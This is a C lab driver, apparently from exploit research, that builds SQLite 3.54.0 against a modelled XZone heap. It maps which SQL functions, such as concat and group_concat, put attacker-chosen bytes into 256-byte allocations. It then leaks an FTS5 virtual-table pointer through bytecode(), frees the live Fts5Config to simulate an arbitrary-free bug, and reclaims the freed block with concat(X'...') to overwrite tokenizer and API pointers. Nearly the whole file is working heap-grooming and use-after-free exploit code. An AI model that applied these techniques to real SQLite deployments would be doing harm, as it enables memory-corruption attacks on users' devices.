/*
 * sim_l256.c - leak256-273 lab driver (SQLite 3.54.0, XZone arena model,
 * Linux x86_64, lab only; no iPhone test, directive COM.md d367d03).
 *
 * Question: which SQL-visible allocations of request 225..256 bytes (XZone
 * class 256) come from the global allocator (sqlite3_malloc64 / sqlite3_realloc,
 * outside the 1200/40 lookaside) and can carry attacker-chosen content?
 *
 * Included: sqlite3_xz.c (3.54.0 amalgamation routed to nb_malloc/nb_free/
 * nb_realloc/nb_size, SQLITE_DEFAULT_MEMSTATUS=0 as in Apple's build) so the
 * driver can inspect sqlite3/Vdbe/lookaside internals and the XZone arena
 * model (xz_arena.c).
 *
 * Modes:
 *   (none)       run all checks, print lines "L256 ..."
 *   fts5-overlap run only the Fts5Config free -> concat overwrite demo
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <stddef.h>
#include <signal.h>
#include <ucontext.h>
#include <unistd.h>

#include "sqlite3_xz.c"

static void l256_segv(int sig, siginfo_t *si, void *uc){
  unsigned long rip = 0;
#if defined(__x86_64__)
  rip = (unsigned long)((ucontext_t *)uc)->uc_mcontext.gregs[REG_RIP];
#endif
  fprintf(stderr, "L256_FAULT sig=%d addr=%p rip=0x%lx\n", sig, si ? si->si_addr : 0, rip);
  fflush(stderr);
  _exit(139);
}

static int in_lookaside(sqlite3 *db, const void *p){
  const unsigned char *u = (const unsigned char *)p;
  const unsigned char *s = (const unsigned char *)db->lookaside.pStart;
  const unsigned char *e = (const unsigned char *)db->lookaside.pEnd;
  return s && u >= s && u < e;
}

static void describ(sqlite3 *db, const char *tag, const void *p){
  size_t req = 0, block = 0; int alive = -1;
  int known = nb_ptr_info((void *)p, &req, &block, &alive);
  printf("L256 %-24s ptr=%p look=%d xz=%d req=%zu block=%zu alive=%d\n",
         tag, p, in_lookaside(db, p), known, req, block, alive);
  fflush(stdout);
}

static void mkhex(char *out, const unsigned char *b, int n){
  static const char h[] = "0123456789ABCDEF";
  int i;
  for(i = 0; i < n; i++){
    out[2*i]   = h[b[i] >> 4];
    out[2*i+1] = h[b[i] & 15];
  }
  out[2*n] = 0;
}

static void pat_bytes(int seed, int n, unsigned char *b){
  int i;
  for(i = 0; i < n; i++) b[i] = (unsigned char)((seed + i * 7) & 0xFF);
}

/* Scan the registers aMem[0..nMem] of a stepped statement: find every Mem
** whose z is an XZone block or a lookaside slot.  Return the register index
** whose z == want, or -1.  Also print the interesting registers. */
static int scan_aMem(sqlite3 *db, Vdbe *pV, const char *tag, const void *want){
  int i, hit = -1;
  Mem *row = pV->pResultRow;
  printf("L256 %-24s nMem=%d nRes=%d pResultRow=%p\n", tag, pV->nMem,
         (int)pV->nResColumn, (void *)row);
  for(i = 0; i <= pV->nMem; i++){
    Mem *m = &pV->aMem[i];
    if( m->z && (m->flags & (MEM_Str | MEM_Blob)) ){
      size_t req = 0, block = 0; int alive = -1;
      int known = nb_ptr_info(m->z, &req, &block, &alive);
      int look = in_lookaside(db, m->z);
      if( known || look || m->z == want ){
        printf("L256 %-24s reg[%d] z=%p n=%d flags=%#x xDel=%p look=%d xz=%d req=%zu block=%zu alive=%d%s\n",
               tag, i, (void *)m->z, m->n, (unsigned)m->flags, (void *)m->xDel,
               look, known, req, block, alive, (m->z == want) ? " <== victim" : "");
      }
      if( want && m->z == want && hit < 0 ) hit = i;
    }
  }
  fflush(stdout);
  return hit;
}

/* Prepare, step once, scan the registers.  Returns register index with want. */
static int run_sql(sqlite3 *db, const char *tag, const char *sql, const void *want){
  sqlite3_stmt *st = 0;
  int rc = sqlite3_prepare_v2(db, sql, -1, &st, 0);
  int hit = -1;
  if( rc != SQLITE_OK ){
    printf("L256 %-24s PREPARE_FAIL rc=%d %s\n", tag, rc, sqlite3_errmsg(db));
    fflush(stdout);
    return -1;
  }
  rc = sqlite3_step(st);
  if( rc != SQLITE_ROW ){
    printf("L256 %-24s STEP rc=%d %s\n", tag, rc, sqlite3_errmsg(db));
    fflush(stdout);
    sqlite3_finalize(st);
    return -1;
  }
  hit = scan_aMem(db, (Vdbe *)st, tag, want);
  sqlite3_finalize(st);
  return hit;
}

int main(int argc, char **argv){
  struct sigaction sa;
  sqlite3 *db = 0;
  char sql[8192], hex[2048];
  unsigned char B250[250], B100[100], B50[50], B120[120];
  int rc, i;
  int overlap_only = (argc > 1 && strcmp(argv[1], "fts5-overlap") == 0);
  int vtab_only = (argc > 1 && strcmp(argv[1], "vtab-overlap") == 0);
  (void)i;

  memset(&sa, 0, sizeof(sa));
  sa.sa_sigaction = l256_segv; sa.sa_flags = SA_SIGINFO;
  sigaction(SIGSEGV, &sa, 0); sigaction(SIGABRT, &sa, 0); sigaction(SIGBUS, &sa, 0);

  rc = sqlite3_open(":memory:", &db);
  if( rc != SQLITE_OK ){ fprintf(stderr, "open failed\n"); return 1; }
  printf("L256 db=%p lookaside pStart=%p pMiddle=%p pEnd=%p sz=%u szTrue=%u nSlot=%d\n",
         (void *)db, (void *)db->lookaside.pStart, (void *)db->lookaside.pMiddle,
         (void *)db->lookaside.pEnd, db->lookaside.sz, db->lookaside.szTrue, db->lookaside.nSlot);
  printf("L256 sizeof: sqlite3=%zu Vdbe=%zu Op=%zu Mem=%zu Fts5Config=%zu\n",
         (size_t)sizeof(sqlite3), sizeof(Vdbe), sizeof(Op), sizeof(Mem), sizeof(Fts5Config));

  pat_bytes(0x10, 250, B250); pat_bytes(0x40, 100, B100);
  pat_bytes(0x80, 50, B50);   pat_bytes(0x05, 120, B120);

  if( !overlap_only && !vtab_only ){
    /* ---- 1. direct global allocation of 251 bytes (class 256) ---- */
    {
      void *p = sqlite3_malloc64(251);
      describ(db, "direct_malloc64_251", p);
      printf("L256 direct_malloc64_251 msize=%llu\n", (unsigned long long)sqlite3_msize(p));
      sqlite3_free(p);
    }

    /* ---- 2. concat(X'250') : sqlite3_malloc64(n+1) ---- */
    {
      sqlite3_stmt *st = 0;
      Vdbe *pV; Mem *m;
      mkhex(hex, B250, 250);
      snprintf(sql, sizeof(sql), "SELECT concat(X'%s')", hex);
      sqlite3_prepare_v2(db, sql, -1, &st, 0);
      rc = sqlite3_step(st);
      pV = (Vdbe *)st;
      scan_aMem(db, pV, "concat250", 0);
      /* OP_Function p3 = 2 -> aMem[2] is the function result; aMem[1] is the
      ** OP_Copy/ResultRow copy returned to the API. */
      m = &pV->aMem[2];
      {
        unsigned char *z = (unsigned char *)m->z;
        size_t req = 0, block = 0; int alive = -1, known = nb_ptr_info(z, &req, &block, &alive);
        int match = (known && req == 251 && block == 256 && m->n == 250 &&
                     memcmp(z, B250, 250) == 0 && z[250] == 0);
        printf("L256 concat250_func_reg rc=%d z=%p xz=%d req=%zu block=%zu alive=%d xDel=%p match=%d\n",
               rc, (void *)z, known, req, block, alive, (void *)m->xDel, match);
      }
      sqlite3_finalize(st);
    }

    /* ---- 2b. concat(X'255') : malloc64(256), 255 chosen bytes + NUL ---- */
    {
      sqlite3_stmt *st = 0; Vdbe *pV; Mem *m;
      unsigned char B255[255]; char hex255[512];
      size_t req = 0, block = 0; int alive = -1, known;
      pat_bytes(0x77, 255, B255);
      mkhex(hex255, B255, 255);
      snprintf(sql, sizeof(sql), "SELECT concat(X'%s')", hex255);
      sqlite3_prepare_v2(db, sql, -1, &st, 0);
      rc = sqlite3_step(st);
      pV = (Vdbe *)st;
      m = &pV->aMem[2];
      known = nb_ptr_info(m->z, &req, &block, &alive);
      printf("L256 concat255_func_reg rc=%d z=%p xz=%d req=%zu block=%zu alive=%d n=%d match=%d nul@255=%d\n",
             rc, (void *)m->z, known, req, block, alive, m->n,
             (m->n == 255 && memcmp(m->z, B255, 255) == 0),
             (m->n == 255 && ((unsigned char *)m->z)[255] == 0));
      sqlite3_finalize(st);
    }

    /* ---- 3. concat_ws('', X'120', X'120') -> 240 bytes, malloc64(241) ---- */
    {
      sqlite3_stmt *st = 0; Vdbe *pV; Mem *m;
      size_t req = 0, block = 0; int alive = -1, known;
      unsigned char W240[240];
      mkhex(hex, B120, 120);
      snprintf(sql, sizeof(sql), "SELECT concat_ws('', X'%s', X'%s')", hex, hex);
      sqlite3_prepare_v2(db, sql, -1, &st, 0);
      rc = sqlite3_step(st);
      pV = (Vdbe *)st;
      m = &pV->aMem[2];
      known = nb_ptr_info(m->z, &req, &block, &alive);
      memcpy(W240, B120, 120); memcpy(W240+120, B120, 120);
      printf("L256 concat_ws240_func_reg rc=%d z=%p xz=%d req=%zu block=%zu alive=%d n=%d match=%d\n",
             rc, (void *)m->z, known, req, block, alive, m->n,
             (m->n == 240 && memcmp(m->z, W240, 240) == 0));
      sqlite3_finalize(st);
    }

    /* ---- 4. printf('%s', 250 bytes) : StrAccum with db -> lookaside? ---- */
    mkhex(hex, B250, 250);
    snprintf(sql, sizeof(sql), "SELECT printf('%%s', CAST(X'%s' AS TEXT))", hex);
    run_sql(db, "printf_250", sql, 0);

    /* ---- 5. X'250' || '' (OP_Concat -> sqlite3VdbeMemGrow) ---- */
    snprintf(sql, sizeof(sql), "SELECT CAST(X'%s' AS TEXT) || ''", hex);
    run_sql(db, "concat_op_250", sql, 0);

    /* ---- 6. hex / upper / replace / concat(zeroblob) / group_concat ---- */
    run_sql(db, "hex_250", "SELECT hex(zeroblob(125))", 0);
    snprintf(sql, sizeof(sql), "SELECT upper(CAST(X'%s' AS TEXT))", hex);
    run_sql(db, "upper_250", sql, 0);
    snprintf(sql, sizeof(sql), "SELECT replace(CAST(X'%s' AS TEXT), 'z', 'y')", hex);
    run_sql(db, "replace_250", sql, 0);
    run_sql(db, "concat_zeroblob250", "SELECT concat(zeroblob(250))", 0);
    snprintf(sql, sizeof(sql), "SELECT group_concat(CAST(X'%s' AS TEXT)) FROM (SELECT 1)", hex);
    run_sql(db, "group_concat_250", sql, 0);

    /* ---- 7. group_concat variable separator: row1 100, row2 sep 50 + 100 ---- */
    {
      char h100[256], h50[128];
      sqlite3_stmt *st = 0; Vdbe *pV;
      mkhex(h100, B100, 100); mkhex(h50, B50, 50);
      sqlite3_exec(db, "CREATE TABLE gc(v,s)", 0, 0, 0);
      snprintf(sql, sizeof(sql),
               "INSERT INTO gc(v,s) VALUES(CAST(X'%s' AS TEXT), ''), (CAST(X'%s' AS TEXT), CAST(X'%s' AS TEXT))",
               h100, h100, h50);
      sqlite3_exec(db, sql, 0, 0, 0);
      sqlite3_prepare_v2(db, "SELECT group_concat(v, s) FROM gc", -1, &st, 0);
      rc = sqlite3_step(st);
      pV = (Vdbe *)st;
      scan_aMem(db, pV, "group_concat_var250", 0);
      {
        unsigned char W[250]; int found = 0, j; size_t req = 0, block = 0; int alive = -1;
        memcpy(W, B100, 100); memcpy(W+100, B50, 50); memcpy(W+150, B100, 100);
        for(j = 0; j <= pV->nMem; j++){
          Mem *m = &pV->aMem[j];
          if( m->z && nb_ptr_info(m->z, &req, &block, &alive) && block == 256 && m->n == 250 &&
              memcmp(m->z, W, 250) == 0 ){
            found = 1;
            printf("L256 group_concat_var250_result reg[%d] z=%p req=%zu block=%zu alive=%d match=1\n",
                   j, (void *)m->z, req, block, alive);
            break;
          }
        }
        if( !found ) printf("L256 group_concat_var250_result NOT_FOUND rc=%d\n", rc);
      }
      sqlite3_finalize(st);
    }

    /* ---- 8. Reuse A: free a 256-o block (Fts5Config stand-in) then concat ---- */
    {
      sqlite3_stmt *st = 0; Vdbe *pV;
      void *victim;
      size_t req = 0, block = 0; int alive = -1;
      int reg;
      mkhex(hex, B250, 250);
      snprintf(sql, sizeof(sql), "SELECT concat(X'%s')", hex);
      sqlite3_prepare_v2(db, sql, -1, &st, 0);
      victim = sqlite3_malloc64(256);
      memset(victim, 0xEE, 256);
      nb_ptr_info(victim, &req, &block, &alive);
      printf("L256 reuse_concat victim_alloc ptr=%p req=%zu block=%zu alive=%d\n", victim, req, block, alive);
      sqlite3_free(victim);
      nb_ptr_info(victim, &req, &block, &alive);
      printf("L256 reuse_concat victim_free  ptr=%p req=%zu block=%zu alive=%d\n", victim, req, block, alive);
      rc = sqlite3_step(st);
      pV = (Vdbe *)st;
      reg = scan_aMem(db, pV, "reuse_concat", victim);
      nb_ptr_info(victim, &req, &block, &alive);
      printf("L256 reuse_concat rc=%d reg=%d same_block=%d req=%zu block=%zu alive=%d content_match=%d nul=%d\n",
             rc, reg, reg >= 0, req, block, alive,
             (reg >= 0 && memcmp(victim, B250, 250) == 0),
             (reg >= 0 && ((unsigned char *)victim)[250] == 0));
      sqlite3_finalize(st);
    }

    /* ---- 9. Reuse B: free a 256-o block then group_concat variable sep ---- */
    {
      sqlite3_stmt *st = 0; Vdbe *pV;
      void *victim;
      size_t req = 0, block = 0; int alive = -1;
      int reg;
      unsigned char W[250];
      memcpy(W, B100, 100); memcpy(W+100, B50, 50); memcpy(W+150, B100, 100);
      sqlite3_prepare_v2(db, "SELECT group_concat(v, s) FROM gc", -1, &st, 0);
      victim = sqlite3_malloc64(256);
      memset(victim, 0xEE, 256);
      sqlite3_free(victim);
      rc = sqlite3_step(st);
      pV = (Vdbe *)st;
      reg = scan_aMem(db, pV, "reuse_gc", victim);
      nb_ptr_info(victim, &req, &block, &alive);
      printf("L256 reuse_gc rc=%d reg=%d same_block=%d req=%zu block=%zu alive=%d content_match=%d\n",
             rc, reg, reg >= 0, req, block, alive,
             (reg >= 0 && memcmp(victim, W, 250) == 0));
      sqlite3_finalize(st);
    }

    /* ---- 10. lookaside exhausted: OP_Concat 250 (request 252) -> XZone class 256? ---- */
    {
      sqlite3_stmt *st = 0; Vdbe *pV;
      void *hold[64]; int nh = 0, j; size_t req = 0, block = 0; int alive = -1;
      int found = 0;
      mkhex(hex, B250, 250);
      snprintf(sql, sizeof(sql), "SELECT CAST(X'%s' AS TEXT) || ''", hex);
      sqlite3_prepare_v2(db, sql, -1, &st, 0);
      for(j = 0; j < 64; j++){
        void *p = sqlite3DbMallocRawNN(db, 1200);
        if( !p ) break;
        if( in_lookaside(db, p) ) hold[nh++] = p; else { sqlite3DbFree(db, p); break; }
      }
      printf("L256 lookaside_exhaust held=%d anStat0=%u anStat2=%u\n", nh,
             db->lookaside.anStat[0], db->lookaside.anStat[2]);
      rc = sqlite3_step(st);
      pV = (Vdbe *)st;
      for(j = 0; j <= pV->nMem; j++){
        Mem *m = &pV->aMem[j];
        if( m->z && nb_ptr_info(m->z, &req, &block, &alive) && block == 256 && m->n == 250 ){
          found = 1;
          printf("L256 concatop_exhaust_result reg[%d] rc=%d z=%p look=%d req=%zu block=%zu alive=%d n=%d\n",
                 j, rc, (void *)m->z, in_lookaside(db, m->z), req, block, alive, m->n);
          break;
        }
      }
      if( !found ) printf("L256 concatop_exhaust_result NOT_FOUND rc=%d\n", rc);
      sqlite3_finalize(st);
      for(j = 0; j < nh; j++) sqlite3DbFree(db, hold[j]);
    }
  }

  /* ---- 11. FTS5: vtab leak -> pConfig, chain, Fts5Config -> concat overwrite ---- */
  {
    sqlite3_stmt *st = 0;
    char r255[260];
    unsigned long long vtab = 0;
    Fts5Table *pTab = 0;
    Fts5Config *pCfg = 0;
    memset(r255, 'r', 255); r255[255] = 0;
    sqlite3_exec(db, "CREATE VIRTUAL TABLE ft USING fts5(a)", 0, 0, 0);
    sqlite3_exec(db, "INSERT INTO ft(ft) VALUES('x')", 0, 0, 0);
    sqlite3_prepare_v2(db, "SELECT p4 FROM bytecode('SELECT rowid FROM ft') WHERE opcode='VOpen'", -1, &st, 0);
    if( sqlite3_step(st) != SQLITE_ROW ){
      printf("L256 fts5_no_vtab_leak err=%s\n", sqlite3_errmsg(db));
      return 1;
    }
    {
      const char *p4 = (const char *)sqlite3_column_text(st, 0);
      if( !p4 || sscanf(p4, "vtab:%llx", &vtab) != 1 || !vtab ){
        printf("L256 fts5_vtab_parse_fail p4=%s\n", p4 ? p4 : "(null)");
        return 1;
      }
    }
    sqlite3_finalize(st);
    pTab = (Fts5Table *)(uintptr_t)vtab;
    pCfg = pTab->pConfig;
    {
      size_t req = 0, block = 0; int alive = -1, known = nb_ptr_info((void *)pTab, &req, &block, &alive);
      printf("L256 fts5_vtab_obj ptr=%p xz=%d req=%zu block=%zu alive=%d\n",
             (void *)pTab, known, req, block, alive);
    }
    if( vtab_only ){
      /* Victim = the leaked Fts5FullTable itself (class 80, 0x48 o): free it
      ** and reclaim it with SQL `concat(X'<79 chosen bytes>')`
      ** (sqlite3_malloc64(80) -> class 80, outside lookaside). */
      sqlite3_stmt *cs = 0; Vdbe *pV; int reg; unsigned char chosen79[79];
      unsigned char *u = (unsigned char *)pTab;
      pat_bytes(0x61, 79, chosen79);
      mkhex(hex, chosen79, 79);
      snprintf(sql, sizeof(sql), "SELECT concat(X'%s')", hex);
      sqlite3_prepare_v2(db, sql, -1, &cs, 0);
      sqlite3_free(pTab);   /* = free(victim) from the corrupted aColName Mem */
      rc = sqlite3_step(cs);
      pV = (Vdbe *)cs;
      reg = scan_aMem(db, pV, "vtab_overlap", pTab);
      printf("L256 vtab_overlap rc=%d reg=%d same_block=%d content_match=%d\n",
             rc, reg, reg >= 0, (reg >= 0 && memcmp(pTab, chosen79, 79) == 0));
      if( reg >= 0 ){
        printf("L256 vtab_overlap pModule=%02x%02x%02x%02x%02x%02x%02x%02x pConfig=%02x%02x%02x%02x%02x%02x%02x%02x pIndex=%02x%02x%02x%02x%02x%02x%02x%02x\n",
               u[0],u[1],u[2],u[3],u[4],u[5],u[6],u[7],
               u[0x18],u[0x19],u[0x1a],u[0x1b],u[0x1c],u[0x1d],u[0x1e],u[0x1f],
               u[0x20],u[0x21],u[0x22],u[0x23],u[0x24],u[0x25],u[0x26],u[0x27]);
        printf("L256 vtab_overlap expect_pConfig=%02x%02x%02x%02x%02x%02x%02x%02x\n",
               chosen79[0x18],chosen79[0x19],chosen79[0x1a],chosen79[0x1b],chosen79[0x1c],chosen79[0x1d],chosen79[0x1e],chosen79[0x1f]);
      }
      fflush(stdout);
      _exit(0);
    }
    {
      size_t req = 0, block = 0; int alive = -1, known;
      known = nb_ptr_info(pCfg, &req, &block, &alive);
      printf("L256 fts5_vtab=%#llx pConfig=%p xz=%d req=%zu block=%zu alive=%d db_ok=%d nCol=%d\n",
             vtab, (void *)pCfg, known, req, block, alive, pCfg->db == db, pCfg->nCol);
      printf("L256 fts5_cfg t.pTok=%p pApi1=%p pApi2=%p zDb=%p zName=%p azCol=%p zRank=%p pzErrmsg=%p\n",
             (void *)pCfg->t.pTok, (void *)pCfg->t.pApi1, (void *)pCfg->t.pApi2,
             (void *)pCfg->zDb, (void *)pCfg->zName, (void *)pCfg->azCol,
             (void *)pCfg->zRank, (void *)pCfg->pzErrmsg);
      printf("L256 chain pConfig.db=%p db.pVdbe=%p db.pVdbe.aOp=%p nOp=%d nOpAlloc=%d\n",
             (void *)pCfg->db, (void *)pCfg->db->pVdbe,
             pCfg->db->pVdbe ? (void *)pCfg->db->pVdbe->aOp : 0,
             pCfg->db->pVdbe ? pCfg->db->pVdbe->nOp : -1,
             pCfg->db->pVdbe ? pCfg->db->pVdbe->nOpAlloc : -1);
      printf("L256 fts5_pTab pIndex=%p pStorage=%p pGlobal=%p\n",
             (void *)pTab->pIndex, (void *)((Fts5FullTable *)pTab)->pStorage,
             (void *)((Fts5FullTable *)pTab)->pGlobal);
    }

    if( overlap_only || 1 ){
      /* Simulate the aColName Mem arbitrary free of the live Fts5Config (256 o)
      ** and reclaim it with SQL `concat(X'<250 chosen bytes>')` (class 256,
      ** sqlite3_malloc64(n+1), outside lookaside). */
      sqlite3_stmt *cs = 0; Vdbe *pV; int reg; void *base;
      unsigned char *u = (unsigned char *)pCfg;
      unsigned char before_t[8];
      unsigned char chosen[250];
      memcpy(before_t, u + 0x80, 8);
      pat_bytes(0x31, 250, chosen);
      mkhex(hex, chosen, 250);
      snprintf(sql, sizeof(sql), "SELECT concat(X'%s')", hex);
      sqlite3_prepare_v2(db, sql, -1, &cs, 0);
      sqlite3_free(pCfg);   /* = free(victim) from the corrupted aColName Mem */
      rc = sqlite3_step(cs);
      pV = (Vdbe *)cs;
      reg = scan_aMem(db, pV, "fts5_overlap", pCfg);
      base = (reg >= 0) ? (void *)pCfg : 0;
      printf("L256 fts5_overlap rc=%d reg=%d same_block=%d content_match=%d\n",
             rc, reg, reg >= 0, (reg >= 0 && memcmp(pCfg, chosen, 250) == 0));
      if( base ){
        printf("L256 fts5_overlap Fts5Config.db_chosen=%d t.pTok_chosen=%d t.pApi1_chosen=%d zName_chosen=%d\n",
               pCfg->db == (sqlite3 *)(uintptr_t)0x3131313131313131ULL ||
               (memcmp(u + 0x00, chosen + 0x00, 8) == 0),
               memcmp(u + 0x80, chosen + 0x80, 8) == 0,
               memcmp(u + 0x90, chosen + 0x90, 8) == 0,
               memcmp(u + 0x18, chosen + 0x18, 8) == 0);
        printf("L256 fts5_overlap before_t=%02x%02x%02x%02x%02x%02x%02x%02x after_t=%02x%02x%02x%02x%02x%02x%02x%02x\n",
               before_t[0],before_t[1],before_t[2],before_t[3],before_t[4],before_t[5],before_t[6],before_t[7],
               u[0x80],u[0x81],u[0x82],u[0x83],u[0x84],u[0x85],u[0x86],u[0x87]);
      }
      fflush(stdout);
      /* Do not sqlite3_close(db): pConfig is dangling on purpose. */
      _exit(0);
    }
  }

  printf("L256 done\n");
  sqlite3_close(db);
  return 0;
}
